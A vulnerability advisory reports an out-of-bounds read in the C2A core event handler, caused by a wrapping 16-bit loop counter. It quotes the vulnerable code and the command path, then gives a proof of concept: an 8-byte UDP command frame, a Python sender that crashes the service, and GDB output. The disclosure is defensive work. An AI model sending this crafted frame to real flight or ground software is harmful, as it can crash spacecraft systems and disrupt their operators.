### Overview

- Vendor : ISSL, The University of Tokyo
- Product : c2a-core
- Version : v3.10.1, develop commit e4bd719
- Vulnerability Class : Out-of-bounds Read (CWE-125)

### Description

A vulnerability was identified in the event handler of C2A core (version 3.10.1, commit e4bd719). The affected function is `EH_search_rule_table_index_by_event_group_()` of the file `src_core/System/EventManager/event_handler.c`. It walks the sorted index backwards with a 16-bit unsigned counter `i` under the loop condition `i >= 0`, which never becomes false. When every rule below the search hit belongs to the requested group, the counter passes zero, wraps to 65535 and the function reads `sorted_idxes[65535]`, far beyond the end of the index array. The six `Cmd_EH_*_RULE_BY_EVENT_GROUP*` commands pass their 32-bit `group` parameter to this function without validating it. A single command frame with `group` = 9 (`EL_CORE_GROUP_EH_MATCH_RULE`, the lowest group that owns registered rules) is sufficient. The read reaches unmapped memory and the process terminates with SIGSEGV.

### Vulnerability details

`src_core/System/EventManager/event_handler.c:854-858` — the search function keeps its counter in a 16-bit variable:

```c
uint16_t found_idx = EH_RULE_MAX;
uint16_t last_found_sorted_idx = 0;
const EH_RuleSortedIndex* p_searched_sorted_idx = NULL;
EH_RuleSortedIndex target_sorted_idx;
uint16_t i;
```

`src_core/System/EventManager/event_handler.c:877-887` — the backward scan has no lower bound. `i >= 0` is always true for `uint16_t`, so once the scan reaches index 0 the counter wraps to 65535 and the next iteration indexes the array far past its end:

```c
for (i = found_idx; i >= 0; --i)
{
  if (event_handler_.sorted_idxes[i].group == group)
  {
    *least_found_sorted_idx = i;
  }
  else
  {
    break;
  }
}
```

`src_core/System/EventManager/event_handler.h:131` — `EH_RULE_MAX` bounds the sorted index:

```c
#define EH_RULE_MAX   (EH_RULE_ID)(EH_RULE_TLM_PAGE_SIZE * EH_RULE_TLM_PAGE_MAX)
```

`src_core/System/EventManager/event_handler.h:240-246` — each sorted-index element is 16 bytes:

```c
typedef struct
{
  EL_GROUP group;           //!< EH_Rule.event.group
  uint32_t local;           //!< EH_Rule.event.local
  uint8_t  duplicate_id;    //!< 同じ {group. local} の rule がある場合の，重複ID
  EH_RULE_ID rule_id;       //!< EventHandler.rules の idx
} EH_RuleSortedIndex;
```

`src_core/System/EventManager/event_handler.h:341-351` — the `sorted_idxes` array declaration inside `EventHandler`:

```c
typedef struct
{
  EH_RuleTable       rule_table;                //!< EH_Rule のテーブル
  EH_RuleSortedIndex sorted_idxes[EH_RULE_MAX]; //!< rules の二分探索用 idx
  EH_LogTable        log_table;                 //!< EH 対応ログテーブル
  EH_ElEventCounter  el_event_counter;          //!< EH_ElEventCounter
  EH_ExecSettings    exec_settings;             //!< 実行時設定
  EH_ExecInfo        exec_info;                 //!< 実行時情報
  EH_RegisterFromCmd reg_from_cmd;              //!< コマンド経由で EH_Rule を登録するときに使う内部状態変数
  EH_TlmInfo         tlm_info;                  //!< tlmのための情報
} EventHandler;
```

The loop stops early only when an entry below `found_idx` carries a different group. `sorted_idxes` has `EH_RULE_MAX` entries (`src_core/System/EventManager/event_handler.h:344`), each 16 bytes (`EH_RuleSortedIndex`, `src_core/System/EventManager/event_handler.h:240-246`). Index 65535 therefore addresses the element 1,048,560 bytes past the start of the array.

`src_core/System/EventManager/event_logger.h:204-216` — `EL_CORE_GROUP_EH_MATCH_RULE` is the 10th member of `EL_CORE_GROUP` and has the value 9:

```c
typedef enum
{
  EL_CORE_GROUP_NULL = 0,             //!< 初期値 or NULL．これは 0 であることを要求 (clear で memset 0x00 をするなら)
  EL_CORE_GROUP_EVENT_LOGGER,         //!< EL
  EL_CORE_GROUP_MODE_MANAGER,
  EL_CORE_GROUP_TASK_DISPATCHER,
  EL_CORE_GROUP_APP_MANAGER,
  EL_CORE_GROUP_TLCD_PAST_TIME,
  EL_CORE_GROUP_TLCD_DEPLOY_BLOCK,
  EL_CORE_GROUP_DCU,
  EL_CORE_GROUP_EVENT_HANDLER,        //!< EH （詳細は event_handler.h 参照）
  EL_CORE_GROUP_EH_MATCH_RULE,        //!< EH_Rule でマッチした（詳細は event_handler.h 参照）
  EL_CORE_GROUP_EH_RESPOND_WITH_HIGHER_LEVEL_RULE,  //!< EH_Rule でマッチしたが，そのルールで対応せずに，上位のルールで対応させた（詳細は event_handler.h 参照）
```

With the `src_user` configuration used for the reproduction, the one of the AOBC flight software repository `ut-issl/c2a-aobc`, 73 rules are registered under 20 groups, and the 22 rules of group 9 occupy the lowest indices of the sorted index. The scan therefore reaches index 0 only for this value. For every other registered group it stops at the first entry of a different group below the search hit, and a group value without a registered rule returns before the scan.

`src_core/System/EventManager/event_handler.c:1808-1813` — the command handler reads the first parameter and forwards it unchanged. The other five by-event-group commands at `:1816-1853` follow the same pattern:

```c
CCP_CmdRet Cmd_EH_INIT_RULE_BY_EVENT_GROUP(const CommonCmdPacket* packet)
{
  EL_GROUP group = (EL_GROUP)CCP_get_param_from_packet(packet, 0, uint32_t);
  EH_init_rule_by_event_group(group);
  return CCP_make_cmd_ret_without_err_code(CCP_EXEC_SUCCESS);
}
```

`src_core/System/EventManager/event_handler.c:1268-1271` — the wrapper hands the group to the executor, which calls the search function at `:1209`:

```c
void EH_init_rule_by_event_group(EL_GROUP group)
{
  EH_exec_func_by_event_group_(group, EH_init_rule);
}
```

`src_core/System/EventManager/event_handler.c:1201-1211` — the executor calls the search function at line 1209:

```c
static void EH_exec_func_by_event_group_(EL_GROUP group,
                                         EH_CHECK_RULE_ACK (*func)(EH_RULE_ID))
{
  uint16_t least_found_sorted_idx = 0;
  uint16_t found_sorted_idx_num = 0;
  EH_RULE_SORTED_INDEX_ACK search_ack;
  uint16_t i;

  search_ack = EH_search_rule_table_index_by_event_group_(group,
                                                          &least_found_sorted_idx,
                                                          &found_sorted_idx_num);
```

`src_core/TlmCmd/command_analyze.c:72-82` — the dispatcher calls the handler of a defined command code after checking only that the declared parameter length equals the length recorded for the command, 4 bytes for the six commands (`src_user/TlmCmd/command_definitions.c:357-362`). The parameter value is not inspected:

```c
if (cmd_func != NULL)
{
  // ここで最低限のパラメタ長チェックをするが， bct_id_t など，内部定義を使っているものは各コマンド内部でもアサーションすること
  uint16_t param_len = CCP_get_param_len(packet);
  if (CA_ckeck_cmd_param_len(cmd_code, param_len) != CA_ACK_OK)
  {
    return CCP_make_cmd_ret(CCP_EXEC_ILLEGAL_LENGTH, (uint32_t)cmd_code);
  }

  return cmd_func(packet);
}
```

`src_user/TlmCmd/command_definitions.c:357-362` — the six by-event-group commands each declare one 4-byte parameter:

```c
  cmd_table[Cmd_CODE_EH_INIT_RULE_BY_EVENT_GROUP].param_size_infos[0].packed_info.bit.first = CA_PARAM_SIZE_TYPE_4BYTE;
  cmd_table[Cmd_CODE_EH_INIT_RULE_BY_EVENT_GROUP_FOR_MULTI_LEVEL].param_size_infos[0].packed_info.bit.first = CA_PARAM_SIZE_TYPE_4BYTE;
  cmd_table[Cmd_CODE_EH_ACTIVATE_RULE_BY_EVENT_GROUP].param_size_infos[0].packed_info.bit.first = CA_PARAM_SIZE_TYPE_4BYTE;
  cmd_table[Cmd_CODE_EH_INACTIVATE_RULE_BY_EVENT_GROUP].param_size_infos[0].packed_info.bit.first = CA_PARAM_SIZE_TYPE_4BYTE;
  cmd_table[Cmd_CODE_EH_ACTIVATE_RULE_BY_EVENT_GROUP_FOR_MULTI_LEVEL].param_size_infos[0].packed_info.bit.first = CA_PARAM_SIZE_TYPE_4BYTE;
  cmd_table[Cmd_CODE_EH_INACTIVATE_RULE_BY_EVENT_GROUP_FOR_MULTI_LEVEL].param_size_infos[0].packed_info.bit.first = CA_PARAM_SIZE_TYPE_4BYTE;
```

`src_core/TlmCmd/command_dispatcher.c:124-127` — inside `CDIS_dispatch_command`, each queued command is executed through `PH_dispatch_command`:

```c
  // 実行時情報を記録しつつコマンドを実行
  cdis->prev.time    = TMGR_get_master_clock();
  cdis->prev.code    = CCP_get_id(&packet_);
  cdis->prev.cmd_ret = PH_dispatch_command(&packet_);
```

`src_core/TlmCmd/packet_handler.c:239-243` — `PH_dispatch_command` passes commands addressed to this OBC to `CA_execute_cmd`:

```c
  if (CCP_get_apid(packet) == CCP_APID_TO_ME)
  {
    // 自分宛てのコマンドの場合は対応処理を呼び出し。
    return CA_execute_cmd(packet);
  }
```

`src_core/System/EventManager/event_handler.c:14` and `:1855` — the event handler, including the six commands, is compiled only when `EL_IS_ENABLE_TLOG` is defined:

```c
#ifdef EL_IS_ENABLE_TLOG
...
#endif  // EL_IS_ENABLE_TLOG
```

`src_user/Settings/System/event_logger_params.h:46` — the same `src_user` configuration defines `EL_IS_ENABLE_TLOG`:

```c
#define EL_IS_ENABLE_TLOG
```

Ground-station commands reach `CA_execute_cmd` through `PH_dispatch_command` (`src_core/TlmCmd/packet_handler.c:242`), which `CDIS_dispatch_command` calls for each command queued for the dispatcher (`src_core/TlmCmd/command_dispatcher.c:127`). The event handler, including the six commands, is compiled only when `EL_IS_ENABLE_TLOG` is defined (`src_core/System/EventManager/event_handler.c:14`, `:1855`); the same `src_user` configuration defines it (`src_user/Settings/System/event_logger_params.h:46`). Line numbers refer to the core sources at the version in the Overview and to the `src_user` files of that configuration; the GDB output below cites the same line numbers.

### PoC

Send the following single UDP command frame to the C2A command service on a fresh instance. The command code is the one of the `src_user` configuration used for the reproduction; the bundled `minimum_user` example registers the same command under code `0x0063`.

| step | command | frame hex | acknowledgement |
|---|---|---|---|
| 1 | `EH_INIT_RULE_BY_EVENT_GROUP`, group 9 | `4e00040000000009` | none |

| offset | field | value | meaning |
|---|---|---|---|
| 0-1 | command ID | `4e00` | `0x004E` = `EH_INIT_RULE_BY_EVENT_GROUP`, little-endian |
| 2-3 | parameter length | `0400` | 4 bytes, little-endian |
| 4-7 | `group` | `00000009` | 9 = `EL_CORE_GROUP_EH_MATCH_RULE`, big-endian |

The attached `poc/eh_init_rule_group9.bin` contains exactly these 8 bytes. A minimal sender is:

```python
#!/usr/bin/env python3
# Target : C2A core 3.10.1 (commit e4bd719) command service (`udp_c2a_service`)
# Run    : python3 poc/send_frame.py <port> poc/eh_init_rule_group9.bin
# Expect : no acknowledgement within 1 s; the service process terminates with signal 11 (SIGSEGV)
import socket
import sys

port = int(sys.argv[1])
with open(sys.argv[2], "rb") as stream:
    payload = stream.read()

sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
sock.settimeout(1.0)
sock.sendto(payload, ("127.0.0.1", port))
try:
    data, _ = sock.recvfrom(4096)
    print("ack", data.hex())
except socket.timeout:
    print("no acknowledgement")
finally:
    sock.close()
```

The attached `poc/send_frame.py` is this script. Run it against the service:

```bash
python3 poc/send_frame.py 22545 poc/eh_init_rule_group9.bin
# no acknowledgement
```

No acknowledgement arrives within 1 second and the service process ends with signal 11. The frames `4e00040000000008`, `4e0004000000000a` and `4e00040000000000` (group 8 / 10 / 0) sent the same way are acknowledged with `00000000` and leave the process running. A frame that declares a 3-byte parameter (`4e00030000000009`) is rejected with status `01000000`; the handler does not run.

### Observation

The service process terminates with signal 11. Under GDB the fault is a 4-byte read at `event_handler.c:879` with `i = 65535`, `group = 9` and `found_idx = 18`. The output below is abridged: the build-time directory prefix of the source paths is replaced by `…`, and its last two lines are the end of the heap and the start of the next mapping from `info proc mappings`.

```text
Program received signal SIGSEGV, Segmentation fault.
0x0000555555559798 in EH_search_rule_table_index_by_event_group_ (group=9, least_found_sorted_idx=0x7fffffffd64e, found_sorted_idx_num=0x7fffffffd650) at …/src_core/System/EventManager/event_handler.c:879
#0  0x0000555555559798 in EH_search_rule_table_index_by_event_group_ (group=9, least_found_sorted_idx=0x7fffffffd64e, found_sorted_idx_num=0x7fffffffd650) at …/src_core/System/EventManager/event_handler.c:879
#1  0x000055555555a0ed in EH_exec_func_by_event_group_ (group=9, func=0x55555555a17e <EH_init_rule>) at …/src_core/System/EventManager/event_handler.c:1209
#2  0x000055555555a28a in EH_init_rule_by_event_group (group=9) at …/src_core/System/EventManager/event_handler.c:1270
#3  0x000055555555b15e in Cmd_EH_INIT_RULE_BY_EVENT_GROUP (packet=0x7fffffffd740) at …/src_core/System/EventManager/event_handler.c:1811
#4  0x000055555555efaa in CA_execute_cmd (packet=0x7fffffffd740) at …/src_core/TlmCmd/command_analyze.c:81
#5  0x0000555555560fa3 in PH_dispatch_command (packet=0x7fffffffd740) at …/src_core/TlmCmd/packet_handler.c:242
i = 65535
found_idx = 18
$1 = 65535
$8 = 0x5555555f5a04
$9 = 0x5555556f59f4
=> 0x555555559798 <EH_search_rule_table_index_by_event_group_+240>: mov (%rdx,%rax,1),%eax
      0x555555611000     0x555555632000    0x21000        0x0  rw-p   [heap]
      0x7ffff7c00000     0x7ffff7c28000    0x28000        0x0  r--p   /usr/lib/x86_64-linux-gnu/libc.so.6
```

`$8` is the address of `sorted_idxes[0]` and `$9` the address of `sorted_idxes[i]`; the difference is 1,048,560 bytes, and `$9` lies in the unmapped gap between the end of the heap and the shared-library region. The faulting instruction loads the 4-byte `group` field of the array element.

### References

- https://github.com/ut-issl/c2a-core (C2A core upstream)
